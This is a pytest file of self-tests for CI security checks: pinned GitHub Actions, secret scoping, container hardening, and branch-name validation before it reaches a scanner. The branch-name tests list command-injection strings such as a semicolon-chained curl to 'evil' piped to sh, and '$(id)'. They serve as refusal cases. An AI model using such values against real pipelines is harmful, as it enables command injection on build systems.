"""Self-tests for the 021-E CI assertion scripts: each one must fail on the insecure shape it guards."""
import importlib.util
import pathlib

HERE = pathlib.Path(__file__).parent
SHA = "3d3c42e5aac5ba805825da76410c181273ba90b1"
DIGEST = "sha256:" + "a" * 64


def load(name):
    spec = importlib.util.spec_from_file_location(name.replace("-", "_"), HERE / f"{name}.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


pinned = load("assert-actions-pinned")
scoping = load("assert-secret-scoping")
container = load("assert-container-hardening")


def write(tmp_path, name, text):
    p = tmp_path / name
    p.write_text(text)
    return str(p)


# US3 scenario 1: every action reference is pinned to an immutable commit digest.
def test_actions_tag_ref_fails(tmp_path):
    f = write(tmp_path, "w.yml", "jobs:\n  a:\n    steps:\n      - uses: actions/checkout@v7\n")
    assert pinned.main([f]) == 1


def test_actions_sha_and_local_refs_pass(tmp_path):
    f = write(tmp_path, "w.yml", f"jobs:\n  a:\n    steps:\n      - uses: actions/checkout@{SHA} # v7\n      - uses: ./.github/actions/x\n")
    assert pinned.main([f]) == 0


# US2 scenario 1: the plan job has no access to write-capable operator secrets.
def test_plan_with_job_level_secret_fails(tmp_path):
    f = write(tmp_path, "infra-plan.yml", "jobs:\n  plan:\n    env:\n      TF_VAR_neon_api_key: ${{ secrets.NEON_API_KEY }}\n    steps: []\n")
    assert scoping.main([f]) == 1


def test_plan_with_operator_secrets_anywhere_fails(tmp_path):
    f = write(tmp_path, "infra-plan.yml", "jobs:\n  plan:\n    steps:\n      - run: tofu plan\n        env:\n          TF_VAR_operator_secrets: ${{ secrets.TF_VAR_OPERATOR_SECRETS }}\n")
    assert scoping.main([f]) == 1


# US2 scenario 2: dependency-install and e2e steps do not have infrastructure secrets in their env.
def test_npm_ci_step_with_secret_fails(tmp_path):
    f = write(tmp_path, "pr-env.yml", "jobs:\n  e:\n    steps:\n      - run: npm ci\n        env:\n          CLOUDFLARE_API_TOKEN: ${{ secrets.CLOUDFLARE_API_TOKEN }}\n")
    assert scoping.main([f]) == 1


def test_npx_step_with_secret_fails(tmp_path):
    f = write(tmp_path, "pr-env.yml", "jobs:\n  e:\n    steps:\n      - run: npx wrangler pages deploy dist\n        env:\n          CLOUDFLARE_API_TOKEN: ${{ secrets.CLOUDFLARE_API_TOKEN }}\n")
    assert scoping.main([f]) == 1


def test_tojson_secrets_at_job_level_fails(tmp_path):
    f = write(tmp_path, "pr-env.yml", "jobs:\n  e:\n    env:\n      ALL: ${{ toJSON(secrets) }}\n    steps: []\n")
    assert scoping.main([f]) == 1


def test_bracket_secret_at_job_level_fails(tmp_path):
    f = write(tmp_path, "pr-env.yml", "jobs:\n  e:\n    env:\n      K: ${{ secrets['NEON_API_KEY'] }}\n    steps: []\n")
    assert scoping.main([f]) == 1


def test_inline_secret_in_npm_run_step_fails(tmp_path):
    f = write(tmp_path, "pr-env.yml", "jobs:\n  e:\n    steps:\n      - run: TOKEN=${{ secrets.CLOUDFLARE_API_TOKEN }} npm run build\n")
    assert scoping.main([f]) == 1


def test_node_script_step_with_secret_fails(tmp_path):
    f = write(tmp_path, "pr-env.yml", "jobs:\n  e:\n    steps:\n      - run: node scripts/x.mjs\n        env:\n          T: ${{ secrets.STRIPE_SECRET_KEY_TEST }}\n")
    assert scoping.main([f]) == 1


def test_step_scoped_secret_on_tofu_step_passes(tmp_path):
    f = write(tmp_path, "pr-env.yml", "jobs:\n  e:\n    env:\n      IMAGE: x/${{ secrets.GCP_PROJECT_ID }}\n    steps:\n      - run: npm ci\n      - run: tofu apply\n        env:\n          TF_VAR_neon_api_key: ${{ secrets.NEON_API_KEY }}\n")
    assert scoping.main([f]) == 0


# US4 scenario 1: the container runs non-root (and base images are digest-pinned).
def test_dockerfile_without_user_fails(tmp_path):
    f = write(tmp_path, "Dockerfile", f"FROM img:1@{DIGEST}\nCMD x\n")
    assert container.main([f]) == 1


def test_dockerfile_root_user_fails(tmp_path):
    f = write(tmp_path, "Dockerfile", f"FROM img:1@{DIGEST}\nUSER root\n")
    assert container.main([f]) == 1


def test_dockerfile_tag_only_base_fails(tmp_path):
    f = write(tmp_path, "Dockerfile", "FROM img:1\nUSER 1000\n")
    assert container.main([f]) == 1


def test_dockerfile_user_only_in_build_stage_fails(tmp_path):
    f = write(tmp_path, "Dockerfile", f"FROM img:1@{DIGEST} AS build\nUSER 1000\nFROM img:2@{DIGEST}\n")
    assert container.main([f]) == 1


def test_hardened_multistage_dockerfile_passes(tmp_path):
    f = write(tmp_path, "Dockerfile", f"FROM img:1@{DIGEST} AS build\nFROM build AS x\nFROM img:2@{DIGEST}\nUSER $APP_UID\n")
    assert container.main([f]) == 0


# US4 scenario 2: management/data services bind to loopback, not all interfaces.
def test_compose_all_interfaces_fails(tmp_path):
    f = write(tmp_path, "docker-compose.yaml", f'services:\n  db:\n    image: postgres:17@{DIGEST}\n    ports:\n      - "5432:5432"\n')
    assert container.main([f]) == 1


def test_compose_loopback_passes(tmp_path):
    f = write(tmp_path, "docker-compose.yaml", f'services:\n  db:\n    image: postgres:17@{DIGEST}\n    ports:\n      - "127.0.0.1:5432:5432"\n')
    assert container.main([f]) == 0


def test_repository_files_pass():
    """The checked-in workflows, Dockerfiles and compose file satisfy all three assertions."""
    import os
    root = HERE.parent.parent
    cwd = os.getcwd()
    os.chdir(root)
    try:
        assert pinned.main([]) == 0
        assert scoping.main([]) == 0
        assert container.main([]) == 0
    finally:
        os.chdir(cwd)


# US4 scenario 3: the branch name reaches the scanner as validated data, never a shell fragment.
import subprocess  # noqa: E402

import pytest  # noqa: E402


def run_branch(name):
    return subprocess.run([str(HERE / "safe-branch-name.sh")], env={"RAW_BRANCH": name, "PATH": "/usr/bin:/bin"},
                          capture_output=True, text=True)


@pytest.mark.parametrize("name", ["main", "021-security-hardening-subspec-e", "claude/fix_1.2"])
def test_safe_branch_names_pass_through(name):
    r = run_branch(name)
    assert r.returncode == 0 and r.stdout.strip() == name


@pytest.mark.parametrize("name", ["a;curl evil|sh", "$(id)", "x`id`", "a b", "a\nb", ""])
def test_unsafe_branch_names_are_refused(name):
    r = run_branch(name)
    assert r.returncode == 1 and r.stdout == ""


def test_sonar_step_uses_the_validated_name_only():
    text = (HERE.parent / "workflows" / "test.yml").read_text()
    assert "-Dsonar.branch.name=${{ steps.sonar_branch.outputs.name }}" in text
    assert "-Dsonar.branch.name=${{ github.head_ref" not in text
